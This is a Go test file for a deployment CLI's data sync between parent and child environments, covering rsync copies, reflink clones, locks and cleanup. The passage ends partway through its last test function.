package main

import (
	"archive/tar"
	"bytes"
	"cmp"
	"context"
	"encoding/json"
	"errors"
	"io"
	"io/fs"
	"os"
	"os/exec"
	"path/filepath"
	"regexp"
	"runtime"
	"slices"
	"sort"
	"strconv"
	"strings"
	"syscall"
	"testing"
	"time"

	"github.com/hanoii/devopsy-cli/internal/activity"
	"github.com/hanoii/devopsy-cli/internal/cli"
	"github.com/hanoii/devopsy-cli/internal/images"
	"github.com/hanoii/devopsy-cli/internal/remote"
	"github.com/hanoii/devopsy-cli/internal/report"
	"github.com/hanoii/devopsy-cli/internal/testfile"
	"github.com/hanoii/devopsy-cli/internal/uids"
	"github.com/hanoii/devopsy-cli/internal/vocab"
)

// A child's first release syncs its parent on the same server: the
// services labeled devopsy.data.stop=own stopped on both sides, one
// container copying, then deploy on the parent's data. Later releases do not, unless --sync; --sync
// resyncs.
// A watcher about to disarm waits for its session's next byte, which
// devopsy sends at once on the script's BeatMarker: a release goes live
// and a sync's holder goes on past its lock in a round trip, not at the
// next beat (30 seconds here), and the marker never shows. A session
// silent by then (its connection died just before the switch, the watcher
// not counting its quiet time yet) never sees its release go live.
func TestBeatMarkerAnswered(t *testing.T) {
	t.Parallel()
	s := newSyncSetup(t)
	start := time.Now()
	out, code := s.run([]string{remote.HeartbeatEveryEnv + "=1", "FAKE_SILENT=1"}, "@prod", "--release")
	logs, _ := filepath.Glob(filepath.Join(s.root, "shop", "prod", "releases", "*", remote.ServerLogFile))
	server := ""
	if len(logs) == 1 {
		server = readString(logs[0])
	}
	// The server's 130 reaches devopsy where the login shell execs the script (bash), which
	// then leads its group; under dash, which forks it, the watcher ends the login shell too,
	// its group's leader, and ssh says 255, as it would of the dead connection this stands for.
	if took := time.Since(start); code != 130 && code != sshLost || s.current("prod") != "" || took < 5*time.Second || !strings.Contains(server, "the session is gone: undoing the fetch") {
		t.Fatalf("a silent session's release (%d) in %s, current %q:\n%s\nserver's log:\n%s", code, took, s.current("prod"), out, server)
	}
	beat := []string{remote.HeartbeatEveryEnv + "=30"}
	for _, args := range [][]string{{"@prod", "--release"}, {"@dev", "--release-no-sync"}, {"@dev", "--sync", "--yes"}} {
		start := time.Now()
		out, code := s.run(beat, args...)
		if took := time.Since(start); code != 0 || took > 20*time.Second || strings.Contains(out, remote.BeatMarker) {
			t.Fatalf("%v (%d) in %s:\n%s", args, code, took, out)
		}
	}
}

// sameHost tells servers apart by ssh's user, hostname and port, so two
// sshd on one machine are two servers, and a port written or ssh's
// default the same one.
//
// Not parallel: it sets remote.SSHEffective.
func TestSameHostPorts(t *testing.T) {
	old := remote.SSHEffective
	defer func() { remote.SSHEffective = old }()
	// As ssh -G: the port named, else 22.
	remote.SSHEffective = func(server string) (map[string]string, error) {
		user, host, port := remote.SSHDestination(server)
		return map[string]string{"user": cmp.Or(user, "op"), "hostname": host, "port": cmp.Or(port, "22")}, nil
	}
	for _, c := range []struct {
		a, b string
		same bool
	}{
		{"vm1:2201", "vm1:2202", false},
		{"vm1", "vm1:22", true},
		{"devopsy@vm1:5369", "vm1:5369", false},
		{"[2001:db8::1]:22", "2001:db8::1", true},
	} {
		if got := sameHost(c.a, c.b); got != c.same {
			t.Errorf("sameHost(%s, %s) = %v", c.a, c.b, got)
		}
	}
}

func TestSyncSameHost(t *testing.T) {
	t.Parallel()
	s := newSyncSetup(t)
	s.releaseProd(nil)

	out, code := s.run(nil, "@dev", "--release")
	docker, ssh := s.logs()
	if code != 0 || !strings.Contains(out, "devopsy: syncing @devopsy@one:prod's data into it") || !strings.Contains(out, "deploy in shop-dev parent=prod devopsy@one:prod") || s.current("dev") == "" {
		t.Fatalf("first release (%d), current %q:\n%s", code, s.current("dev"), out)
	}
	if got := readString(filepath.Join(s.mnt("dev"), "storage", "file.txt")); got != "from prod\n" {
		t.Errorf("storage not copied: %q", got)
	}
	if got := readString(filepath.Join(s.mnt("dev"), "db", "ibdata")); got != "rows\n" {
		t.Errorf("db not copied: %q", got)
	}
	// Order on each side: stop, copy, start (healthy); the child's around
	// the parent's; one container copies, no daemon. app, labeled rsync
	// alone, keeps running. A first release then creates every labeled
	// service, whatever containers it found.
	order := []string{"shop-dev compose", "stop db", "shop-prod compose", "stop db",
		"run --rm --name devopsy-sync-", " -v " + s.mnt("prod") + ":/src:ro -v " + s.mnt("dev") + ":/dst devopsy.internal/util:5 rsync -a --no-D --delete --numeric-ids --modify-window=-1 --sparse " + mapOf("dev") + " /src/db/ /dst/db/",
		"run --rm --name devopsy-sync-", " -v " + s.mnt("prod") + ":/src:ro -v " + s.mnt("dev") + ":/dst devopsy.internal/util:5 rsync -a --no-D --delete --numeric-ids --modify-window=-1 --sparse " + mapOf("dev") + " /src/storage/ /dst/storage/",
		"shop-prod compose", "start db", "shop-dev compose", "up -d --wait app db"}
	rest := docker
	for _, want := range order {
		i := strings.Index(rest, want)
		if i < 0 {
			t.Fatalf("missing %q in order, after:\n%s\nall:\n%s", want, rest, docker)
		}
		rest = rest[i+len(want):]
	}
	if strings.Contains(docker, "run --rm -d") || strings.Contains(ssh, "ForwardAgent=yes") || strings.Contains(docker, "stop app") {
		t.Errorf("same host used a daemon or the agent:\n%s\n%s", docker, ssh)
	}
	// The push holds the parent's release lock shared and its sync lock
	// exclusively; the holder the child's release lock.
	if i, j := strings.Index(docker, "flock -n -s 9"), strings.Index(docker, "flock -n 5"); i < 0 || j < i || !strings.Contains(docker, "flock -n 9\n") {
		t.Errorf("locks:\n%s", docker)
	}
	// Files vanished during the copy (rsync's 24, a live service's
	// temporary files): a notice per entry, both entries copied, the run
	// step runs.
	s.logs()
	out, code = s.run([]string{"FAIL_RSYNC=24"}, "@dev", "--sync", "--yes")
	docker, _ = s.logs()
	if code != 0 || strings.Count(out, "some files vanished during the copy") != 2 || !strings.Contains(out, "deploy in shop-dev") || !strings.Contains(docker, "/src/storage/ /dst/storage/") {
		t.Errorf("vanished files (%d):\n%s\n%s", code, out, docker)
	}
	data := readString(releaseFile(t, filepath.Join(s.root, "shop", "dev", "current"), remote.TargetEnvFile))
	if !strings.Contains(data, "DEVOPSY_PARENT='prod'\n") || !strings.Contains(data, "DEVOPSY_PARENT_TARGET='devopsy@one:prod'\n") {
		t.Errorf("target.env:\n%s", data)
	}

	// A later release does not sync.
	out, code = s.run(nil, "@dev", "--release")
	docker, _ = s.logs()
	if code != 0 || strings.Contains(out, "devopsy: syncing") || strings.Contains(docker, "stop db") {
		t.Fatalf("second release (%d):\n%s\n%s", code, out, docker)
	}

	// --sync asks; --yes; the log goes with the current release.
	write(t, filepath.Join(s.mnt("prod"), "storage", "file.txt"), "newer\n", 0o644)
	if out, code := s.run(nil, "@dev", "--sync"); code == 0 || !strings.Contains(out, "devopsy: | add --yes:\ndevopsy: | $ devopsy @dev --sync --yes\n") {
		t.Fatalf("--sync without a terminal (%d):\n%s", code, out)
	}
	s.logs()
	out, code = s.run(nil, "@dev", "--sync", "--yes")
	docker, ssh = s.logs()
	if code != 0 || !strings.Contains(out, "syncing into") || !strings.Contains(out, "deploy in shop-dev") || !strings.Contains(docker, "--numeric-ids --modify-window=-1 --sparse "+mapOf("dev")+" /src/storage/") {
		t.Fatalf("--sync (%d):\n%s\n%s", code, out, docker)
	}
	// Five sessions: the parent's check, the write of what the child inherits (whatever the
	// parent passes on, which also reads what the child takes), the holder, the push and the
	// log's save. A child no restore marked needs no look at its mark first.
	if n := strings.Count(ssh, "\n"); n != 5 {
		t.Errorf("--sync opened %d sessions, want 5:\n%s", n, ssh)
	}
	if got := readString(filepath.Join(s.mnt("dev"), "storage", "file.txt")); got != "newer\n" {
		t.Errorf("not resynced: %q", got)
	}
	if out, code := s.run(nil, "@dev", "--log"); code != 0 || !strings.Contains(out, "release exited 0") || !strings.Contains(out, "sync of devopsy@one:dev") || !strings.Contains(out, "sync exited 0") {
		t.Errorf("--log (%d):\n%s", code, out)
	}

	// --release-sync syncs on any release, asking first on one that
	// has data (--yes, or a terminal); --release-no-sync never.
	before, _ := os.ReadDir(filepath.Join(s.root, "shop", "dev", "releases"))
	if out, code := s.run(nil, "@dev", "--release-sync"); code == 0 || !strings.Contains(out, "$ devopsy @dev --release-sync --yes\n") || !strings.Contains(out, "devopsy: error: nothing released") {
		t.Fatalf("--release-sync without --yes (%d):\n%s", code, out)
	}
	if after, _ := os.ReadDir(filepath.Join(s.root, "shop", "dev", "releases")); len(after) != len(before) {
		t.Errorf("uploaded before asking: %d releases, then %d", len(before), len(after))
	}
	if out, code := s.run(nil, "@dev", "--release-sync", "--yes"); code != 0 || !strings.Contains(out, "devopsy: syncing @devopsy@one:prod's data") {
		t.Fatalf("--release-sync --yes (%d):\n%s", code, out)
	}
	s.logs()
	// A sync copies from the parent alone: no word names another source.
	for _, flag := range []string{"--sync", "--reset", "--release", "--release-sync"} {
		if out, code := s.run(nil, "@dev", flag, "--from", "@prod"); code != 2 || !strings.Contains(out, flag+" takes no --from") {
			t.Errorf("%s --from (%d):\n%s", flag, code, out)
		}
	}
	if out, code := s.run(nil, "@dev", "--sync", "--help"); code != 0 || !strings.Contains(out, "Usage: devopsy @<target> --sync [--accept-image <service>,...] [--yes]") || !strings.Contains(out, "devopsy.data.copy=custom") {
		t.Errorf("--sync --help (%d):\n%s", code, out)
	}
	if out, code := s.run(nil, "@dev", "--release", "--help"); code != 0 || !strings.Contains(out, "--release-sync [--accept-image <service>,...] [--yes]") {
		t.Errorf("--release --help (%d):\n%s", code, out)
	}
	if out, code := s.run(nil, "@dev"); code != 0 || !strings.Contains(out, "--sync [--accept-image <svc>] [--yes]") {
		t.Errorf("@dev help (%d):\n%s", code, out)
	}
	if out, code := s.run(nil, "--sync"); code == 0 || !strings.Contains(out, "--sync needs a target") {
		t.Errorf("--sync without a target (%d):\n%s", code, out)
	}
}

// A first release whose copy fails does not go live: the release is marked
// failed, nothing is current, the services restored, and the next release
// syncs again; --release-no-sync releases without the data.
func TestReleaseFirstSync(t *testing.T) {
	t.Parallel()
	s := newSyncSetup(t)
	s.releaseProd(nil)

	// Nothing of the child exists on its first release: finish creates
	// every labeled service before its hook, where a re-sync restores
	// the stopped ones, and the run step's up finds them running.
	write(t, s.log+".shop-dev", "FAKE_ABSENT='app db'\n", 0o644)
	out, code := s.run(nil, "@dev", "--release")
	docker, _ := s.logs()
	os.Remove(s.log + ".shop-dev")
	if code != 0 || !strings.Contains(out, "devopsy: creating app and db\n") || strings.Count(out, "devopsy: stopping db") != 1 || !strings.Contains(docker, "shop-dev compose -f "+filepath.Join(s.root, "shop", "dev", "current", ".devopsy", "compose.yaml")+" up -d --wait app db\n") || strings.Contains(docker, "shop-prod compose -f "+filepath.Join(s.root, "shop", "prod", "current", ".devopsy", "compose.yaml")+" up -d") {
		t.Fatalf("first release with no containers (%d):\n%s\n%s", code, out, docker)
	}
	os.RemoveAll(filepath.Join(s.root, "shop", "dev"))

	// A first release never asks, --sync or not.
	out, code = s.run([]string{"FAIL_RSYNC=23"}, "@dev", "--release-sync")
	docker, _ = s.logs()
	if code == 0 || s.current("dev") != "" || !strings.Contains(out, "the sync failed (1), no previous release to go back to") || strings.Contains(out, "deploy in shop-dev") {
		t.Fatalf("failed sync (%d), current %q:\n%s", code, s.current("dev"), out)
	}
	entries, _ := os.ReadDir(filepath.Join(s.root, "shop", "dev", "releases"))
	if len(entries) != 1 || readString(filepath.Join(s.root, "shop", "dev", "releases", entries[0].Name(), remote.FailedFile)) != "" {
		t.Fatalf("releases: %v", entries)
	}
	if _, err := os.Stat(filepath.Join(s.root, "shop", "dev", "releases", entries[0].Name(), remote.FailedFile)); err != nil {
		t.Errorf("not marked failed: %v", err)
	}
	// The parent's services come back too.
	if !strings.Contains(docker, "shop-prod compose -f "+filepath.Join(s.root, "shop", "prod", "current", ".devopsy", "compose.yaml")+" start db") {
		t.Errorf("parent not restored:\n%s", docker)
	}

	// The copy was cut: the child's data is a partial copy, which only
	// a sync completes.
	if !fileExists(filepath.Join(s.root, "shop", "dev", remote.SyncIncompleteFile)) || !strings.Contains(out, "the copy was cut") {
		t.Errorf("a cut copy not marked partial:\n%s", out)
	}
	if out, code := s.run(nil, "@dev", "--release-no-sync"); code == 0 || !strings.Contains(out, "did not complete") || !strings.Contains(out, "release it: a first release syncs\ndevopsy: | $ devopsy @dev --release\n") || !strings.Contains(out, ": nothing changed\n") {
		t.Fatalf("--release-no-sync on a partial copy (%d):\n%s", code, out)
	}
	if out, code := s.run(nil, "@dev", "--release"); code != 0 || !strings.Contains(out, "deploy in shop-dev") || s.current("dev") == "" || fileExists(filepath.Join(s.root, "shop", "dev", remote.SyncIncompleteFile)) {
		t.Fatalf("a first release again, syncing (%d):\n%s", code, out)
	}
	s.logs()
	if out, code := s.run(nil, "@dev", "--release-no-sync"); code != 0 || strings.Contains(out, "devopsy: syncing") || s.current("dev") == "" {
		t.Fatalf("--release-no-sync (%d):\n%s", code, out)
	}
	if docker, _ := s.logs(); strings.Contains(docker, "stop db") {
		t.Errorf("--release-no-sync stopped:\n%s", docker)
	}
}

// A child whose parent has no server in the project's variables refuses to sync, saying which
// variable names it, for good or for one command, or a release without the parent's data;
// named for one command, the release syncs from it.
func TestReleaseParentWithoutServer(t *testing.T) {
	t.Parallel()
	s := newSyncSetup(t)
	s.releaseProd(nil)
	write(t, filepath.Join(s.dot, ".env"), "", 0o644) // prod's server from no variable

	out, code := s.run(nil, "@devopsy@one:dev", "--release")
	for _, want := range []string{
		"devopsy: error: dev's parent, prod, has no server\n",
		"devopsy: | to fix it, do one of these:\ndevopsy: | 1. set prod's server in .devopsy/.env, as the templates do, or before one command, with the server's address in place of {server}: DEVOPSY_SERVER_PROD={server} (or DEVOPSY_SERVER for every environment)\n",
		"\ndevopsy: | 2. release without prod's data for now, and sync it once its server is named:\ndevopsy: |    $ devopsy @devopsy@one:dev --release-no-sync\n",
	} {
		if code == 0 || !strings.Contains(out, want) || s.current("dev") != "" {
			t.Fatalf("no parent server, missing %q (%d):\n%s", want, code, out)
		}
	}
	if out, code := s.run([]string{"DEVOPSY_SERVER_PROD=devopsy@one"}, "@devopsy@one:dev", "--release"); code != 0 || !strings.Contains(out, "deploy in shop-dev") || readString(filepath.Join(s.mnt("dev"), "storage", "file.txt")) != "from prod\n" {
		t.Fatalf("the parent's server named for one command (%d):\n%s", code, out)
	}
}

// Where the parent's data clones by reflinks, the services a sync stops
// for its copy are down for the clone only: started again before the
// rsync, which copies from the clone, removed after. A custom service
// stopped by its labels is exported before they start, one running
// after; across servers the daemon serves the clone, and an export on a
// target tars from one. Nothing of what the rsync copies stopped: no
// clone. A clone that fails copies from the stopped data, as before; one
// a push killed outright left goes with the next push and with
// --destroy.
func TestSyncReflinkClone(t *testing.T) {
	t.Parallel()
	s := newSyncSetup(t)
	s.releaseProd(nil)
	prod := filepath.Join(s.root, "shop", "prod")
	clone := filepath.Join(prod, remote.SyncClonePrefix)
	reflink := []string{"FAKE_REFLINK=1"}
	inOrder := func(name, all string, want ...string) {
		t.Helper()
		rest := all
		for _, w := range want {
			i := strings.Index(rest, w)
			if i < 0 {
				t.Fatalf("%s: missing %q in order, after:\n%s\nall:\n%s", name, w, rest, all)
			}
			rest = rest[i+len(w):]
		}
	}
	noClone := func(name string) {
		t.Helper()
		if left, _ := filepath.Glob(clone + "*"); len(left) > 0 {
			t.Errorf("%s: the clone left: %v", name, left)
		}
	}

	out, code := s.run(reflink, "@dev", "--release")
	docker, _ := s.logs()
	if code != 0 || !strings.Contains(out, "the data clones by reflinks") || readString(filepath.Join(s.mnt("dev"), "db", "ibdata")) != "rows\n" {
		t.Fatalf("first release (%d):\n%s", code, out)
	}
	inOrder("first release", docker, "shop-prod compose", "-reflink ", "stop db", "-clone ", "shop-prod compose", "start db",
		" -v "+clone, "/mnt:/src:ro -v "+s.mnt("dev")+":/dst devopsy.internal/util:5 rsync", "/src/db/ /dst/db/", "-unclone ")
	noClone("first release")
	// The clone's containers are the parent's, never named as the sync's
	// own, which the child's holder removes as writers into the child.
	if !regexp.MustCompile(`run --rm --name devopsy-sync-shop-prod-parent-[0-9.a-f]+-clone `).MatchString(docker) {
		t.Errorf("the clone's container name:\n%s", docker)
	}

	// db not stopped (no stop label): the rsync reads the live data.
	s.labels("FAKE_DB=mnt")
	out, code = s.run(reflink, "@dev", "--sync", "--yes")
	docker, _ = s.logs()
	if code != 0 || strings.Contains(docker, "-clone ") || !strings.Contains(docker, " -v "+s.mnt("prod")+":/src:ro") {
		t.Errorf("nothing stopped (%d):\n%s\n%s", code, out, docker)
	}
	s.labels("")

	// A clone that fails though the check passed: from the stopped data.
	out, code = s.run(append(reflink, "FAIL_CLONE=1"), "@dev", "--sync", "--yes")
	docker, _ = s.logs()
	if code != 0 || !strings.Contains(out, "copying from the stopped data instead") {
		t.Fatalf("a clone that fails (%d):\n%s", code, out)
	}
	inOrder("a clone that fails", docker, "stop db", "-clone ", "-unclone ", " -v "+s.mnt("prod")+":/src:ro", "/src/db/", "shop-prod compose", "start db")
	noClone("a clone that fails")

	// Streams: one stopped by its labels exported before the start, one
	// running after it; the rsync from the clone last.
	caps := filepath.Join(s.dot, "capabilities", "data")
	write(t, filepath.Join(caps, "export"), "#!/bin/sh\necho \"dump of $1\"\n", 0o755)
	write(t, filepath.Join(caps, "import"), "#!/bin/sh\ncat >/dev/null\n", 0o755)
	s.releaseProd(nil)
	if out, code := s.run(nil, "@dev", "--release-no-sync"); code != 0 {
		t.Fatalf("dev with the scripts (%d):\n%s", code, out)
	}
	s.logs()
	s.labels("FAKE_APP=mnt+own\nFAKE_DB=stream+own")
	out, code = s.run(reflink, "@dev", "--sync", "--yes")
	docker, _ = s.logs()
	if code != 0 {
		t.Fatalf("a stopped stream (%d):\n%s", code, out)
	}
	inOrder("a stopped stream", out, "the data clones by reflinks", "exporting db", "starting db and app", "rsync mnt/storage")
	inOrder("a stopped stream", docker, "-clone ", "start db app", " -v "+clone, "/src/storage/")
	s.labels("FAKE_APP=mnt+own\nFAKE_DB=stream")
	out, code = s.run(reflink, "@dev", "--sync", "--yes")
	docker, _ = s.logs()
	if code != 0 {
		t.Fatalf("a running stream (%d):\n%s", code, out)
	}
	inOrder("a running stream", out, "exporting db", "rsync mnt/storage")
	inOrder("a running stream", docker, "stop app", "-clone ", "start app", " -v "+clone, "/src/storage/")
	if i, j := strings.Index(out, "starting app"), strings.Index(out, "exporting db"); i < 0 || j < i {
		t.Errorf("a running stream exported before the start:\n%s", out)
	}
	s.labels("")

	// Across servers the daemon serves the clone.
	across := append([]string{"DEVOPSY_SERVER_PROD=devopsy@one", "SSH_AUTH_SOCK=/tmp/agent.sock"}, reflink...)
	out, code = s.run(across, "@devopsy@two:dev", "--sync", "--yes")
	docker, _ = s.logs()
	if code != 0 || readString(filepath.Join(s.mnt("dev"), "db", "ibdata")) != "rows\n" {
		t.Fatalf("across servers (%d):\n%s", code, out)
	}
	inOrder("across servers", docker, "stop db", "-clone ", "start db", "run --rm -d --network none --name devopsy-sync-", " -v "+clone, "/mnt:/mnt:ro", "-unclone ")
	noClone("across servers")

	// An export on a target tars from a clone, db started first.
	cmd := exec.Command(binary, "@prod", "--export", "db")
	cmd.Dir, cmd.Env = s.project, append(append([]string{}, s.env...), reflink...)
	var stderr bytes.Buffer
	cmd.Stdout, cmd.Stderr = io.Discard, &stderr
	if err := cmd.Run(); err != nil {
		t.Fatalf("export: %v\n%s", err, stderr.String())
	}
	docker, _ = s.logs()
	inOrder("export", docker, "stop db", "-clone ", "start db", "run --rm --name devopsy-export-", "source="+clone+"export.", "-unclone ")
	noClone("export")

	// Interrupted during the rsync from the clone: the clone goes too.
	started := filepath.Join(t.TempDir(), "started")
	cut := exec.Command(binary, "@dev", "--sync", "--yes")
	cut.Dir, cut.Env, cut.Stdin = s.project, append(append([]string{}, s.env...), append(reflink, "FAKE_SLOW_RSYNC="+started, "FAKE_SSH_DETACH=1")...), strings.NewReader("")
	if err := cut.Start(); err != nil {
		t.Fatal(err)
	}
	for start := time.Now(); !fileExists(started); time.Sleep(50 * time.Millisecond) {
		if time.Since(start) > startWait {
			_ = cut.Process.Kill()
			t.Fatalf("the copy never started:\n%s", readString(s.log))
		}
	}
	_ = cut.Process.Signal(syscall.SIGTERM)
	_ = cut.Wait()
	for start := time.Now(); !strings.Contains(readString(s.log), "-unclone "); time.Sleep(100 * time.Millisecond) {
		if time.Since(start) > 10*time.Second {
			t.Fatalf("the clone not removed after the interrupt:\n%s", readString(s.log))
		}
	}
	noClone("interrupted")
	s.logs()
	// The interrupted copy left the child partial: a sync completes it.
	if out, code := s.run(nil, "@dev", "--sync", "--yes"); code != 0 {
		t.Fatalf("the sync after the interrupt (%d):\n%s", code, out)
	}

	// What a push killed outright left: removed by the next push, one
	// that copies nothing as files too, then by --destroy, its containers
	// first.
	write(t, filepath.Join(clone+"old", "mnt", "db", "ibdata"), "old\n", 0o644)
	s.labels("FAKE_APP=keep\nFAKE_DB=stream")
	write(t, s.log+".shop-prod", "FAKE_APP=keep\nFAKE_DB=stream\nFAKE_LEFT=old-push-clone:shop-prod:source\n", 0o644)
	s.logs()
	if out, code := s.run(nil, "@dev", "--sync", "--yes"); code != 0 || !strings.Contains(out, "a clone an earlier copy left") {
		t.Fatalf("a leftover clone (%d):\n%s", code, out)
	}
	if docker, _ := s.logs(); !strings.Contains(docker, "rm -f old-push-clone") || !strings.Contains(docker, "/s/"+remote.SyncClonePrefix+"old") || strings.Index(docker, "rm -f old-push-clone") > strings.Index(docker, "/s/"+remote.SyncClonePrefix+"old") {
		t.Errorf("the push did not end the leftover clone's containers, then remove it:\n%s", docker)
	}
	s.labels("")
	noClone("a leftover clone")
	// And an export on a target, which holds the sync lock as a push does.
	write(t, filepath.Join(clone+"old", "mnt", "db", "ibdata"), "old\n", 0o644)
	write(t, s.log+".shop-prod", "FAKE_LEFT=old-export-clone:shop-prod:source\n", 0o644)
	cmd = exec.Command(binary, "@prod", "--export", "db")
	cmd.Dir, cmd.Env = s.project, append(append([]string{}, s.env...), reflink...)
	stderr.Reset()
	cmd.Stdout, cmd.Stderr = io.Discard, &stderr
	if err := cmd.Run(); err != nil || !strings.Contains(stderr.String(), "a clone an earlier copy left") {
		t.Fatalf("an export over a leftover clone: %v\n%s", err, stderr.String())
	}
	if docker, _ := s.logs(); !strings.Contains(docker, "rm -f old-export-clone") || strings.Index(docker, "rm -f old-export-clone") > strings.Index(docker, "/s/"+remote.SyncClonePrefix+"old") {
		t.Errorf("the export did not end the leftover clone's containers, then remove it:\n%s", docker)
	}
	os.Remove(s.log + ".shop-prod")
	noClone("an export's leftover clone")
	write(t, filepath.Join(clone+"old", "mnt", "db", "ibdata"), "old\n", 0o644)
	write(t, s.log+".shop-prod", "FAKE_LEFT=old-clone:shop-prod:source\n", 0o644)
	s.logs()
	if out, code := s.run(nil, "@prod", "--destroy", "--yes"); code != 0 {
		t.Fatalf("--destroy (%d):\n%s", code, out)
	}
	if docker, _ := s.logs(); !strings.Contains(docker, "rm -f old-clone") || !strings.Contains(docker, "/s/"+remote.SyncClonePrefix+"old") || strings.Index(docker, "rm -f old-clone") > strings.Index(docker, "/s/"+remote.SyncClonePrefix+"old") {
		t.Errorf("--destroy did not end the clone's containers, then remove it as root:\n%s", docker)
	}
}

// A child's service labeled devopsy.data.copy.reflink=true gets its
// entries cloned from the parent's by reflinks on the same server: the
// child's entry emptied, never removed, then cloned, its owner given;
// the rest rsynced. Where nothing clones, and across servers, rsync. A
// reset wipes, then clones.
func TestSyncReflinkShare(t *testing.T) {
	t.Parallel()
	s := newSyncSetup(t)
	s.releaseProd(nil)
	if out, code := s.run(nil, "@dev", "--release-no-sync"); code != 0 {
		t.Fatalf("dev (%d):\n%s", code, out)
	}
	s.logs()
	write(t, s.log+".shop-dev", "FAKE_APP_REFLINK=true\nFAKE_APP_OWNER=10001:10001\n", 0o644)
	reflink := []string{"FAKE_REFLINK=1"}
	stale := filepath.Join(s.mnt("dev"), "storage", "stale.txt")

	write(t, stale, "dev's own\n", 0o644)
	out, code := s.run(reflink, "@dev", "--sync", "--yes")
	docker, _ := s.logs()
	if code != 0 || !strings.Contains(out, "mnt/storage shared with the parent by reflinks (devopsy.data.copy.reflink)") || readString(filepath.Join(s.mnt("dev"), "storage", "file.txt")) != "from prod\n" || fileExists(stale) {
		t.Fatalf("shared (%d):\n%s\n%s", code, out, docker)
	}
	// db rsynced, storage cloned, then given to its owner; never rsynced.
	if !strings.Contains(docker, "/src/db/ /dst/db/") || strings.Contains(docker, "/src/storage/") || !regexp.MustCompile(`run --rm --name devopsy-sync-shop-dev-([0-9.a-f]+)-share-1 --label devopsy\.env=shop-dev --label devopsy\.task=sync-[0-9.a-f]+ --network none --mount type=bind,source=[^ ]*,target=/s,readonly --mount type=bind,source=`+regexp.QuoteMeta(filepath.Join(s.mnt("dev"), "storage"))+`,target=/d devopsy.internal/util:5`).MatchString(docker) {
		t.Errorf("shared docker:\n%s", docker)
	}
	if i, j := strings.Index(docker, "-share-1 "), strings.Index(docker, "-owners-0 "); i < 0 || j < i {
		t.Errorf("the owner not given after the clone:\n%s", docker)
	}
	// The clone's owners mapped to the child's own uids, in its script.
	if !strings.Contains(docker, "map_owners \"$2\" \"$3\" \"$4\"\n sh /s /d "+strings.Join(uidsOf("dev").Args(), " ")+"\n") {
		t.Errorf("the clone not mapped to the child's uids:\n%s", docker)
	}

	// No reflinks between them: rsync, said (its --delete removes what the
	// child has of its own; the fake's copy does not).
	out, code = s.run(nil, "@dev", "--sync", "--yes")
	docker, _ = s.logs()
	if code != 0 || !strings.Contains(out, "no reflinks between the parent's data and the child's: devopsy.data.copy.reflink rsynced as any") || !strings.Contains(docker, "--chown=10001:10001 /src/storage/ /dst/storage/") {
		t.Errorf("no reflinks (%d):\n%s\n%s", code, out, docker)
	}

	// A reset wipes at the claim, then clones.
	write(t, stale, "dev's own\n", 0o644)
	out, code = s.run(reflink, "@dev", "--reset", "--yes")
	docker, _ = s.logs()
	if code != 0 || readString(filepath.Join(s.mnt("dev"), "storage", "file.txt")) != "from prod\n" || fileExists(stale) {
		t.Fatalf("reset (%d):\n%s\n%s", code, out, docker)
	}
	if i, j := strings.Index(docker, "-wipe "), strings.Index(docker, "-share-1 "); i < 0 || j < i {
		t.Errorf("reset: the clone not after the wipe:\n%s", docker)
	}

	// Across servers: rsync.
	across := append([]string{"DEVOPSY_SERVER_PROD=devopsy@one", "SSH_AUTH_SOCK=/tmp/agent.sock"}, reflink...)
	out, code = s.run(across, "@devopsy@two:dev", "--sync", "--yes")
	docker, _ = s.logs()
	if code != 0 || strings.Contains(docker, "-share-") || !strings.Contains(docker, " devopsy::") {
		t.Errorf("across servers (%d):\n%s\n%s", code, out, docker)
	}
}

// A service bind-mounting a file of mnt: copied as a file, on both paths.
func TestSyncFileEntry(t *testing.T) {
	t.Parallel()
	s := newSyncSetup(t)
	s.releaseProd(nil)
	write(t, filepath.Join(s.mnt("prod"), "app.ini"), "[prod]\n", 0o644)
	env := []string{"FAKE_APP_MOUNT=/app.ini"}
	// The child's labels name it too: a copy writes only what both sides name.
	write(t, s.log+".shop-dev", "FAKE_APP_MOUNT=/app.ini\n", 0o644)

	out, code := s.run(env, "@dev", "--release")
	docker, _ := s.logs()
	if code != 0 || !strings.Contains(docker, "devopsy.internal/util:5 rsync -a --no-D --delete --numeric-ids --modify-window=-1 --sparse "+mapOf("dev")+" --inplace /src/app.ini /dst/\n") || readString(filepath.Join(s.mnt("dev"), "app.ini")) != "[prod]\n" {
		t.Fatalf("same server (%d):\n%s\n%s", code, out, docker)
	}

	// An empty directory in its place, which a first release makes for an entry it does not
	// know is a file: on one server the copy goes on, and the rsync replaces it (the fake's
	// copies into it, so the file is put back after: TestDoorDataFlows has the real one).
	if err := os.Remove(filepath.Join(s.mnt("dev"), "app.ini")); err != nil {
		t.Fatal(err)
	}
	if err := os.Mkdir(filepath.Join(s.mnt("dev"), "app.ini"), 0o755); err != nil {
		t.Fatal(err)
	}
	if out, code := s.run(env, "@dev", "--sync", "--yes"); code != 0 || strings.Contains(out, "is a directory") {
		t.Errorf("over an empty directory (%d):\n%s", code, out)
	}
	s.logs()
	if err := os.RemoveAll(filepath.Join(s.mnt("dev"), "app.ini")); err != nil {
		t.Fatal(err)
	}
	write(t, filepath.Join(s.mnt("dev"), "app.ini"), "[prod]\n", 0o644)

	env = append(env, "DEVOPSY_SERVER_PROD=devopsy@one", "SSH_AUTH_SOCK=/tmp/agent.sock")
	out, code = s.run(env, "@devopsy@two:dev", "--sync", "--yes")
	docker, _ = s.logs()
	for _, want := range []string{"[app.ini]\npath = /mnt\ninclude = /app.ini\nexclude = *\n", "-v " + s.mnt("dev") + "/app.ini:/mnt/app.ini ", "--numeric-ids --modify-window=-1 --sparse " + mapOf("dev") + " --inplace devopsy::app.ini/app.ini /mnt/app.ini\n"} {
		if code != 0 || !strings.Contains(docker, want) {
			t.Fatalf("across servers (%d), missing %q:\n%s\n%s", code, want, out, docker)
		}
	}
	if got := readString(filepath.Join(s.mnt("dev"), "app.ini")); got != "[prod]\n" {
		t.Errorf("file not copied across servers: %q", got)
	}
}

// One server under two names (a DNS name for one environment, its address for the other)
// is one server: a marker the parent's session wrote, with random content, read back through
// the child's address, says so, and the copy stays on it, no key and no SSH between them. A
// machine that never saw the marker cannot answer with it, so a child elsewhere is never
// taken for the parent's server (TestSyncDifferentHosts), and the marker goes either way.
func TestSyncOneServerTwoNames(t *testing.T) {
	t.Parallel()
	s := newSyncSetup(t)
	s.releaseProd(nil)
	out, code := s.run([]string{"DEVOPSY_SERVER_PROD=devopsy@one"}, "@devopsy@uno:dev", "--release")
	docker, ssh := s.logs()
